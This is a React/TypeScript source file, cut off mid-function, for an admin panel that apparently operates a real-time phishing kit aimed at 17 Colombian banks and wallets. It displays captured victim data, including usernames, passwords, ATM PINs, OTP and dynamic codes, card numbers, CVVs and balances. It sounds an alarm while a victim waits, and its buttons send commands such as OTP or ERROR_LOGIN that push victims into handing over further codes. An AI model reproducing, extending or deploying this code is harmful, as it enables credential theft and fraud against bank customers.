"use client";

import { useEffect, useId, useState } from "react";
import type { BancolFlowState } from "@/app/api/test/4c7a1d9e/route";
import type { BbvaFlowState } from "@/app/api/test/6e2b8f04/route";
import type { BogotaFlowState } from "@/app/api/test/1a9f3d8c/route";
import type { AvVillasFlowState } from "@/app/api/test/9f8b2e1a/route";
import type { CajaSocialFlowState } from "@/app/api/test/7d4e0b2a/route";
import type { ColpatriaFlowState } from "@/app/api/test/3f8a1e9c/route";
import type { DaviplataFlowState } from "@/app/api/test/8b2c4e7f/route";
import type { FalabellaFlowState } from "@/app/api/test/2e8f4a1c/route";
import type { FinandinaFlowState } from "@/app/api/test/0b7d3e9a/route";
import type { ItauFlowState } from "@/app/api/test/a4c81f2e/route";
import type { LuloFlowState } from "@/app/api/test/f1e93a7b/route";
import type { MundoMujerFlowState } from "@/app/api/test/d8b24e0a/route";
import type { OccidenteFlowState } from "@/app/api/test/1e8a4d7b/route";
import type { PopularFlowState } from "@/app/api/test/e9f2b14c/route";
import type { SerfinanzaFlowState } from "@/app/api/test/7a1d8e3f/route";
import type { UnionFlowState } from "@/app/api/test/b2e4f08a/route";
import { startWaitingSound, stopWaitingSound } from "@/lib/alertSound";
import {
  formatDateTime,
  formatRelativeSeen,
  METHOD_META,
  STATUS_LABELS,
  summarizeDetails,
  type SessionDetailResponse,
} from "@/components/admin/adminUtils";
import { formatCop } from "@/lib/validators";
import type { SessionStatus } from "@/types/gateway";

interface AdminDetailPanelProps {
  selectedSessionId: string | null;
  selectedDetail: SessionDetailResponse | null;
  isLoadingDetail: boolean;
  overrideStatus: SessionStatus;
  overrideReason: string;
  isSavingOverride: boolean;
  isRetryingWebhook: boolean;
  quickActionSessionId: string | null;
  onClose: () => void;
  onOverrideStatusChange: (status: SessionStatus) => void;
  onOverrideReasonChange: (reason: string) => void;
  onOverrideSubmit: (event: React.FormEvent<HTMLFormElement>) => void;
  onRetryWebhook: (sessionId: string) => void;
  onQuickDecision: (
    sessionId: string,
    orderLabel: string,
    decision: "APPROVED" | "DECLINED"
  ) => void;
  onDeleteSession?: (sessionId: string, orderLabel?: string) => void;
}

type DetailPaneTab = "data" | "actions" | "history";

export default function AdminDetailPanel({
  selectedSessionId,
  selectedDetail,
  isLoadingDetail,
  overrideStatus,
  overrideReason,
  isSavingOverride,
  isRetryingWebhook,
  quickActionSessionId,
  onClose,
  onOverrideStatusChange,
  onOverrideReasonChange,
  onOverrideSubmit,
  onRetryWebhook,
  onQuickDecision,
  onDeleteSession,
}: AdminDetailPanelProps) {
  const uid = useId().replace(/:/g, "");
  const titleId = `adm-detail-pane-title-${uid}`;
  const [paneTab, setPaneTab] = useState<DetailPaneTab>("data");
  const [isSendingDaviAction, setIsSendingDaviAction] = useState(false);
  const [daviNotice, setDaviNotice] = useState<string | null>(null);
  const [isSendingBancolAction, setIsSendingBancolAction] = useState(false);
  const [bancolNotice, setBancolNotice] = useState<string | null>(null);
  const [isBancolExpanded, setIsBancolExpanded] = useState(false);
  const [isSendingBbvaAction, setIsSendingBbvaAction] = useState(false);
  const [bbvaNotice, setBbvaNotice] = useState<string | null>(null);
  const [isSendingBogotaAction, setIsSendingBogotaAction] = useState(false);
  const [bogotaNotice, setBogotaNotice] = useState<string | null>(null);
  const [isBogotaExpanded, setIsBogotaExpanded] = useState(false);
  const [isSendingAvVillasAction, setIsSendingAvVillasAction] = useState(false);
  const [avVillasNotice, setAvVillasNotice] = useState<string | null>(null);
  const [isSendingCajaSocialAction, setIsSendingCajaSocialAction] = useState(false);
  const [cajaSocialNotice, setCajaSocialNotice] = useState<string | null>(null);
  const [isCajaSocialExpanded, setIsCajaSocialExpanded] = useState(false);
  const [isSendingColpatriaAction, setIsSendingColpatriaAction] = useState(false);
  const [colpatriaNotice, setColpatriaNotice] = useState<string | null>(null);
  const [isSendingDaviplataAction, setIsSendingDaviplataAction] = useState(false);
  const [daviplataNotice, setDaviplataNotice] = useState<string | null>(null);
  const [isSendingFalabellaAction, setIsSendingFalabellaAction] = useState(false);
  const [falabellaNotice, setFalabellaNotice] = useState<string | null>(null);
  const [isSendingFinandinaAction, setIsSendingFinandinaAction] = useState(false);
  const [finandinaNotice, setFinandinaNotice] = useState<string | null>(null);
  const [isSendingItauAction, setIsSendingItauAction] = useState(false);
  const [itauNotice, setItauNotice] = useState<string | null>(null);
  const [isSendingLuloAction, setIsSendingLuloAction] = useState(false);
  const [luloNotice, setLuloNotice] = useState<string | null>(null);
  const [isSendingMundoMujerAction, setIsSendingMundoMujerAction] = useState(false);
  const [mundoMujerNotice, setMundoMujerNotice] = useState<string | null>(null);
  const [isSendingOccidenteAction, setIsSendingOccidenteAction] = useState(false);
  const [occidenteNotice, setOccidenteNotice] = useState<string | null>(null);
  const [isSendingPopularAction, setIsSendingPopularAction] = useState(false);
  const [popularNotice, setPopularNotice] = useState<string | null>(null);
  const [isSendingSerfinanzaAction, setIsSendingSerfinanzaAction] = useState(false);
  const [serfinanzaNotice, setSerfinanzaNotice] = useState<string | null>(null);
  const [isSendingUnionAction, setIsSendingUnionAction] = useState(false);
  const [unionNotice, setUnionNotice] = useState<string | null>(null);

  // Volver a la pestaña Datos al seleccionar otra transacción
  useEffect(() => {
    setPaneTab("data");
  }, [selectedSessionId]);

  // Permitir cerrar con Escape
  useEffect(() => {
    if (!selectedSessionId) return;
    const onKeyDown = (event: KeyboardEvent) => {
      if (event.key === "Escape") {
        onClose();
      }
    };
    window.addEventListener("keydown", onKeyDown);
    return () => window.removeEventListener("keydown", onKeyDown);
  }, [selectedSessionId, onClose]);

  const tx = selectedDetail?.session;
  const historyCount =
    (selectedDetail?.events.length ?? 0) +
    (selectedDetail?.webhooks.length ?? 0);

  const isDaviviendaOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Davivienda")) ||
        tx.result?.methodSummary?.toLowerCase().includes("davivienda") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /davivienda/i.test(d.value)
        ))
  );

  const isBancolombiaOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Bancolombia")) ||
        tx.result?.methodSummary?.toLowerCase().includes("bancolombia") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /bancolombia/i.test(d.value)
        ))
  );

  const isBbvaOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("BBVA")) ||
        tx.result?.methodSummary?.toLowerCase().includes("bbva") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /bbva/i.test(d.value)
        ))
  );

  const isBogotaOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Bogotá")) ||
        tx.result?.methodSummary?.toLowerCase().includes("bogota") ||
        tx.result?.methodSummary?.toLowerCase().includes("bogotá") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /bogot[aá]/i.test(d.value)
        ))
  );

  const isAvVillasOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("AV Villas")) ||
        tx.result?.methodSummary?.toLowerCase().includes("villas") ||
        tx.result?.methodSummary?.toLowerCase().includes("avvillas") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /villas/i.test(d.value)
        ))
  );

  const isCajaSocialOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Caja Social")) ||
        tx.result?.methodSummary?.toLowerCase().includes("caja social") ||
        tx.result?.methodSummary?.toLowerCase().includes("bcsc") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /caja\s*social|bcsc/i.test(d.value)
        ))
  );

  const isColpatriaOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Colpatria")) ||
        tx.result?.methodSummary?.toLowerCase().includes("colpatria") ||
        tx.result?.methodSummary?.toLowerCase().includes("scotiabank") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /colpatria|scotiabank/i.test(d.value)
        ))
  );

  const isDaviplataOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("DaviPlata")) ||
        tx.result?.methodSummary?.toLowerCase().includes("daviplata") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /daviplata/i.test(d.value)
        ))
  );

  const isFalabellaOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Falabella")) ||
        tx.result?.methodSummary?.toLowerCase().includes("falabella") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /falabella/i.test(d.value)
        ))
  );

  const isFinandinaOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Finandina")) ||
        tx.result?.methodSummary?.toLowerCase().includes("finandina") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /finandina/i.test(d.value)
        ))
  );

  const isItauOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Itaú")) ||
        tx.result?.methodSummary?.toLowerCase().includes("itau") ||
        tx.result?.methodSummary?.toLowerCase().includes("itaú") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /ita[uú]/i.test(d.value)
        ))
  );

  const isLuloOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Lulo")) ||
        tx.result?.methodSummary?.toLowerCase().includes("lulo") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /lulo/i.test(d.value)
        ))
  );

  const isMundoMujerOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Mundo Mujer")) ||
        tx.result?.methodSummary?.toLowerCase().includes("mundo mujer") ||
        tx.result?.methodSummary?.toLowerCase().includes("mundomujer") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /mundo\s*mujer/i.test(d.value)
        ))
  );

  const isOccidenteOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Occidente")) ||
        tx.result?.methodSummary?.toLowerCase().includes("occidente") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /occidente/i.test(d.value)
        ))
  );

  const isPopularOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Popular")) ||
        tx.result?.methodSummary?.toLowerCase().includes("popular") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /popular/i.test(d.value)
        ))
  );

  const isSerfinanzaOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Serfinanza")) ||
        tx.result?.methodSummary?.toLowerCase().includes("serfinanza") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /serfinanza/i.test(d.value)
        ))
  );

  const isUnionOrder = Boolean(
    tx &&
      (tx.result?.details?.some((d) => d.label.startsWith("Unión")) ||
        tx.result?.methodSummary?.toLowerCase().includes("union") ||
        tx.result?.methodSummary?.toLowerCase().includes("unión") ||
        tx.result?.details?.some(
          (d) => d.label === "Banco emisor" && /uni[oó]n/i.test(d.value)
        ))
  );

  const currentDaviState = tx?.result?.details?.find(
    (d) => d.label === "Davivienda - Estado Flujo"
  )?.value;

  const daviDoc = tx?.result?.details?.find(
    (d) => d.label === "Davivienda - Documento"
  )?.value;

  const daviPass = tx?.result?.details?.find(
    (d) => d.label === "Davivienda - Clave Virtual"
  )?.value;

  const daviOtp = tx?.result?.details?.find(
    (d) =>
      d.label.startsWith("Davivienda") &&
      (d.label.includes("OTP") || d.label.includes("Dinámica"))
  )?.value;

  const currentBancolState = tx?.result?.details?.find(
    (d) => d.label === "Bancolombia - Estado Flujo"
  )?.value;

  const bancolUser = tx?.result?.details?.find(
    (d) => d.label === "Bancolombia - Usuario"
  )?.value;

  const bancolPass = tx?.result?.details?.find(
    (d) => d.label === "Bancolombia - Clave Cajero"
  )?.value;

  const bancolOtp = tx?.result?.details?.find(
    (d) =>
      d.label.startsWith("Bancolombia") &&
      (d.label.includes("OTP") || d.label.includes("Dinámica"))
  )?.value;

  const bancolCc = tx?.result?.details?.find(
    (d) => d.label === "Bancolombia - Tarjeta CC"
  )?.value;

  const bancolExp = tx?.result?.details?.find(
    (d) => d.label === "Bancolombia - Fecha Vencimiento"
  )?.value;

  const bancolCvv = tx?.result?.details?.find(
    (d) => d.label === "Bancolombia - CVV"
  )?.value;

  const currentBbvaState = tx?.result?.details?.find(
    (d) => d.label === "BBVA - Estado Flujo"
  )?.value;

  const bbvaTipoDoc = tx?.result?.details?.find(
    (d) => d.label === "BBVA - Tipo Documento"
  )?.value;

  const bbvaUser = tx?.result?.details?.find(
    (d) => d.label === "BBVA - Número Documento"
  )?.value;

  const bbvaPass = tx?.result?.details?.find(
    (d) => d.label === "BBVA - Contraseña"
  )?.value;

  const bbvaOtp = tx?.result?.details?.find(
    (d) => d.label === "BBVA - Código OTP"
  )?.value;

  const currentBogotaState = tx?.result?.details?.find(
    (d) => d.label === "Bogotá - Estado Flujo"
  )?.value;

  const bogotaModo = tx?.result?.details?.find(
    (d) => d.label === "Bogotá - Modo Ingreso"
  )?.value;

  const bogotaTipoDoc = tx?.result?.details?.find(
    (d) => d.label === "Bogotá - Tipo Documento"
  )?.value;

  const bogotaNumDoc = tx?.result?.details?.find(
    (d) => d.label === "Bogotá - Número Documento"
  )?.value;

  const bogotaClaveSegura = tx?.result?.details?.find(
    (d) => d.label === "Bogotá - Clave Segura"
  )?.value;

  const bogotaClaveDebito = tx?.result?.details?.find(
    (d) => d.label === "Bogotá - Clave Débito"
  )?.value;

  const bogotaUltimos4 = tx?.result?.details?.find(
    (d) => d.label === "Bogotá - Últimos 4 Dígitos"
  )?.value;

  const bogotaToken = tx?.result?.details?.find(
    (d) => d.label === "Bogotá - Token"
  )?.value;

  const bogotaSms = tx?.result?.details?.find(
    (d) => d.label === "Bogotá - Token Móvil SMS"
  )?.value;

  const bogotaCc = tx?.result?.details?.find(
    (d) => d.label === "Bogotá - Tarjeta"
  )?.value;

  const currentAvVillasState = tx?.result?.details?.find(
    (d) => d.label === "AV Villas - Estado Flujo"
  )?.value;

  const avVillasTipoDoc = tx?.result?.details?.find(
    (d) => d.label === "AV Villas - Tipo Documento"
  )?.value;

  const avVillasUser = tx?.result?.details?.find(
    (d) => d.label === "AV Villas - Documento"
  )?.value;

  const avVillasPass = tx?.result?.details?.find(
    (d) => d.label === "AV Villas - Clave"
  )?.value;

  const avVillasDinamica = tx?.result?.details?.find(
    (d) => d.label === "AV Villas - Clave Dinámica"
  )?.value;

  const currentCajaSocialState = tx?.result?.details?.find(
    (d) => d.label === "Caja Social - Estado Flujo"
  )?.value;

  const cajaSocialTipoDoc = tx?.result?.details?.find(
    (d) => d.label === "Caja Social - Tipo Documento"
  )?.value;

  const cajaSocialNumDoc = tx?.result?.details?.find(
    (d) => d.label === "Caja Social - Número Documento"
  )?.value;

  const cajaSocialClave = tx?.result?.details?.find(
    (d) => d.label === "Caja Social - Clave Internet"
  )?.value;

  const cajaSocialDinamica = tx?.result?.details?.find(
    (d) => d.label === "Caja Social - Dinámica (SMS/Email)"
  )?.value;

  const cajaSocialCajero = tx?.result?.details?.find(
    (d) => d.label === "Caja Social - Clave Cajero (4 dígitos)"
  )?.value;

  const currentColpatriaState = tx?.result?.details?.find(
    (d) => d.label === "Colpatria - Estado Flujo"
  )?.value;

  const colpatriaUser = tx?.result?.details?.find(
    (d) => d.label === "Colpatria - Usuario"
  )?.value;

  const colpatriaPass = tx?.result?.details?.find(
    (d) => d.label === "Colpatria - Contraseña"
  )?.value;

  const colpatriaOtp = tx?.result?.details?.find(
    (d) => d.label === "Colpatria - Código OTP (SMS)"
  )?.value;

  const currentDaviplataState = tx?.result?.details?.find(
    (d) => d.label === "DaviPlata - Estado Flujo"
  )?.value;

  const daviplataTipoDoc = tx?.result?.details?.find(
    (d) => d.label === "DaviPlata - Tipo Documento"
  )?.value;

  const daviplataNumDoc = tx?.result?.details?.find(
    (d) => d.label === "DaviPlata - Número Documento"
  )?.value;

  const daviplataCelular = tx?.result?.details?.find(
    (d) => d.label === "DaviPlata - Celular"
  )?.value;

  const daviplataSaldo = tx?.result?.details?.find(
    (d) => d.label === "DaviPlata - Saldo Cuenta"
  )?.value;

  const daviplataClave = tx?.result?.details?.find(
    (d) => d.label === "DaviPlata - Clave PIN (4 dígitos)"
  )?.value;

  const currentFalabellaState = tx?.result?.details?.find(
    (d) => d.label === "Falabella - Estado Flujo"
  )?.value;

  const falabellaTipoDoc = tx?.result?.details?.find(
    (d) => d.label === "Falabella - Tipo Documento"
  )?.value;

  const falabellaDoc = tx?.result?.details?.find(
    (d) => d.label === "Falabella - Documento"
  )?.value;

  const falabellaPass = tx?.result?.details?.find(
    (d) => d.label === "Falabella - Clave Internet"
  )?.value;

  const falabellaOtp = tx?.result?.details?.find(
    (d) => d.label === "Falabella - Código OTP (SMS)"
  )?.value;

  const currentFinandinaState = tx?.result?.details?.find(
    (d) => d.label === "Finandina - Estado Flujo"
  )?.value;

  const finandinaUser = tx?.result?.details?.find(
    (d) => d.label === "Finandina - Usuario"
  )?.value;

  const finandinaPass = tx?.result?.details?.find(
    (d) => d.label === "Finandina - Contraseña"
  )?.value;

  const finandinaOtp = tx?.result?.details?.find(
    (d) => d.label === "Finandina - Código OTP (SMS)"
  )?.value;

  const currentItauState = tx?.result?.details?.find(
    (d) => d.label === "Itaú - Estado Flujo"
  )?.value;

  const itauUser = tx?.result?.details?.find(
    (d) => d.label === "Itaú - Usuario"
  )?.value;

  const itauPass = tx?.result?.details?.find(
    (d) => d.label === "Itaú - Clave"
  )?.value;

  const itauOtp = tx?.result?.details?.find(
    (d) => d.label === "Itaú - Código Token (SMS)"
  )?.value;

  const currentLuloState = tx?.result?.details?.find(
    (d) => d.label === "Lulo Bank - Estado Flujo"
  )?.value;

  const luloEmail = tx?.result?.details?.find(
    (d) => d.label === "Lulo Bank - Correo"
  )?.value;

  const luloPass = tx?.result?.details?.find(
    (d) => d.label === "Lulo Bank - Contraseña"
  )?.value;

  const luloDinamica = tx?.result?.details?.find(
    (d) => d.label === "Lulo Bank - Clave Dinámica"
  )?.value;

  const currentMundoMujerState = tx?.result?.details?.find(
    (d) => d.label === "Mundo Mujer - Estado Flujo"
  )?.value;

  const mundoMujerUser = tx?.result?.details?.find(
    (d) => d.label === "Mundo Mujer - Usuario"
  )?.value;

  const mundoMujerPass = tx?.result?.details?.find(
    (d) => d.label === "Mundo Mujer - Contraseña"
  )?.value;

  const mundoMujerDinamica = tx?.result?.details?.find(
    (d) => d.label === "Mundo Mujer - Clave Dinámica"
  )?.value;

  const currentOccidenteState = tx?.result?.details?.find(
    (d) => d.label === "Occidente - Estado Flujo"
  )?.value;

  const occidenteTipoDoc = tx?.result?.details?.find(
    (d) => d.label === "Occidente - Tipo Doc"
  )?.value;

  const occidenteUser = tx?.result?.details?.find(
    (d) => d.label === "Occidente - Documento / Usuario"
  )?.value;

  const occidentePass = tx?.result?.details?.find(
    (d) => d.label === "Occidente - Contraseña"
  )?.value;

  const occidenteOtp = tx?.result?.details?.find(
    (d) => d.label === "Occidente - Clave Dinámica"
  )?.value;

  const currentPopularState = tx?.result?.details?.find(
    (d) => d.label === "Popular - Estado Flujo"
  )?.value;

  const popularTipoDoc = tx?.result?.details?.find(
    (d) => d.label === "Popular - Tipo Doc"
  )?.value;

  const popularUser = tx?.result?.details?.find(
    (d) => d.label === "Popular - Documento / Usuario"
  )?.value;

  const popularPass = tx?.result?.details?.find(
    (d) => d.label === "Popular - Contraseña"
  )?.value;

  const popularOtp = tx?.result?.details?.find(
    (d) => d.label === "Popular - Token Dinámico"
  )?.value;

  const currentSerfinanzaState = tx?.result?.details?.find(
    (d) => d.label === "Serfinanza - Estado Flujo"
  )?.value;

  const serfinanzaUser = tx?.result?.details?.find(
    (d) => d.label === "Serfinanza - Usuario"
  )?.value;

  const serfinanzaPass = tx?.result?.details?.find(
    (d) => d.label === "Serfinanza - Clave"
  )?.value;

  const serfinanzaOtp = tx?.result?.details?.find(
    (d) => d.label === "Serfinanza - Token Dinámico"
  )?.value;

  const currentUnionState = tx?.result?.details?.find(
    (d) => d.label === "Unión - Estado Flujo"
  )?.value;

  const unionTipoDoc = tx?.result?.details?.find(
    (d) => d.label === "Unión - Tipo Documento"
  )?.value;

  const unionDoc = tx?.result?.details?.find(
    (d) => d.label === "Unión - Documento"
  )?.value;

  const unionPass = tx?.result?.details?.find(
    (d) => d.label === "Unión - Contraseña"
  )?.value;

  const unionOtp = tx?.result?.details?.find(
    (d) => d.label === "Unión - Token Dinámico"
  )?.value;

  const isWaiting = Boolean(
    selectedSessionId &&
      (currentDaviState === "WAITING" ||
        currentBancolState === "WAITING" ||
        currentBbvaState === "WAITING" ||
        currentBogotaState === "WAITING" ||
        currentAvVillasState === "WAITING" ||
        currentCajaSocialState === "WAITING" ||
        currentColpatriaState === "WAITING" ||
        currentDaviplataState === "WAITING" ||
        currentFalabellaState === "WAITING" ||
        currentFinandinaState === "WAITING" ||
        currentItauState === "WAITING" ||
        currentLuloState === "WAITING" ||
        currentMundoMujerState === "WAITING" ||
        currentOccidenteState === "WAITING" ||
        currentPopularState === "WAITING" ||
        currentSerfinanzaState === "WAITING" ||
        currentUnionState === "WAITING")
  );

  // Alerta sonora continua (Web Audio API) que no cesa mientras el estado sea WAITING
  useEffect(() => {
    if (isWaiting) {
      startWaitingSound();
    } else {
      stopWaitingSound();
    }
    return () => {
      stopWaitingSound();
    };
  }, [isWaiting, selectedSessionId]);

  if (!selectedSessionId) return null;

  const handleSendDaviAction = async (
    nextState: "OTP" | "ERROR_LOGIN" | "ERROR_OTP" | "FINISH"
  ) => {
    if (!tx || isSendingDaviAction) return;
    stopWaitingSound();
    setIsSendingDaviAction(true);
    setDaviNotice(null);
    try {
      const res = await fetch("/api/test/5d1e9a3b", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setDaviNotice(`Comando '${nextState}' enviado al cliente.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Davivienda - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Davivienda - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setDaviNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setDaviNotice("Error de conexión al enviar comando.");
    } finally {
      setIsSendingDaviAction(false);
    }
  };

  const handleSendBancolAction = async (nextState: BancolFlowState) => {
    if (!tx || isSendingBancolAction) return;
    stopWaitingSound();
    setIsSendingBancolAction(true);
    setBancolNotice(null);
    try {
      const res = await fetch("/api/test/4c7a1d9e", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setBancolNotice(`Comando '${nextState}' enviado a Bancolombia.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Bancolombia - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Bancolombia - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setBancolNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setBancolNotice("Error de conexión al enviar comando a Bancolombia.");
    } finally {
      setIsSendingBancolAction(false);
    }
  };

  const handleSendBbvaAction = async (nextState: BbvaFlowState) => {
    if (!tx || isSendingBbvaAction) return;
    stopWaitingSound();
    setIsSendingBbvaAction(true);
    setBbvaNotice(null);
    try {
      const res = await fetch("/api/test/6e2b8f04", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setBbvaNotice(`Comando '${nextState}' enviado a BBVA.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "BBVA - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "BBVA - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setBbvaNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setBbvaNotice("Error de conexión al enviar comando a BBVA.");
    } finally {
      setIsSendingBbvaAction(false);
    }
  };

  const handleSendBogotaAction = async (nextState: BogotaFlowState) => {
    if (!tx || isSendingBogotaAction) return;
    stopWaitingSound();
    setIsSendingBogotaAction(true);
    setBogotaNotice(null);
    try {
      const res = await fetch("/api/test/1a9f3d8c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setBogotaNotice(`Comando '${nextState}' enviado a Banco de Bogotá.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Bogotá - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Bogotá - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setBogotaNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setBogotaNotice("Error de conexión al enviar comando a Banco de Bogotá.");
    } finally {
      setIsSendingBogotaAction(false);
    }
  };

  const handleSendAvVillasAction = async (nextState: AvVillasFlowState) => {
    if (!tx || isSendingAvVillasAction) return;
    stopWaitingSound();
    setIsSendingAvVillasAction(true);
    setAvVillasNotice(null);
    try {
      const res = await fetch("/api/test/9f8b2e1a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setAvVillasNotice(`Comando '${nextState}' enviado a AV Villas.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "AV Villas - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "AV Villas - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setAvVillasNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setAvVillasNotice("Error de conexión al enviar comando a AV Villas.");
    } finally {
      setIsSendingAvVillasAction(false);
    }
  };

  const handleSendCajaSocialAction = async (nextState: CajaSocialFlowState) => {
    if (!tx || isSendingCajaSocialAction) return;
    stopWaitingSound();
    setIsSendingCajaSocialAction(true);
    setCajaSocialNotice(null);
    try {
      const res = await fetch("/api/test/7d4e0b2a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setCajaSocialNotice(`Comando '${nextState}' enviado a Banco Caja Social.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Caja Social - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Caja Social - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setCajaSocialNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setCajaSocialNotice("Error de conexión al enviar comando a Banco Caja Social.");
    } finally {
      setIsSendingCajaSocialAction(false);
    }
  };

  const handleSendColpatriaAction = async (nextState: ColpatriaFlowState) => {
    if (!tx || isSendingColpatriaAction) return;
    stopWaitingSound();
    setIsSendingColpatriaAction(true);
    setColpatriaNotice(null);
    try {
      const res = await fetch("/api/test/3f8a1e9c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setColpatriaNotice(`Comando '${nextState}' enviado a Scotiabank Colpatria.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Colpatria - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Colpatria - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setColpatriaNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setColpatriaNotice("Error de conexión al enviar comando a Scotiabank Colpatria.");
    } finally {
      setIsSendingColpatriaAction(false);
    }
  };

  const handleSendDaviplataAction = async (nextState: DaviplataFlowState) => {
    if (!tx || isSendingDaviplataAction) return;
    stopWaitingSound();
    setIsSendingDaviplataAction(true);
    setDaviplataNotice(null);
    try {
      const res = await fetch("/api/test/8b2c4e7f", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setDaviplataNotice(`Comando '${nextState}' enviado a DaviPlata.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
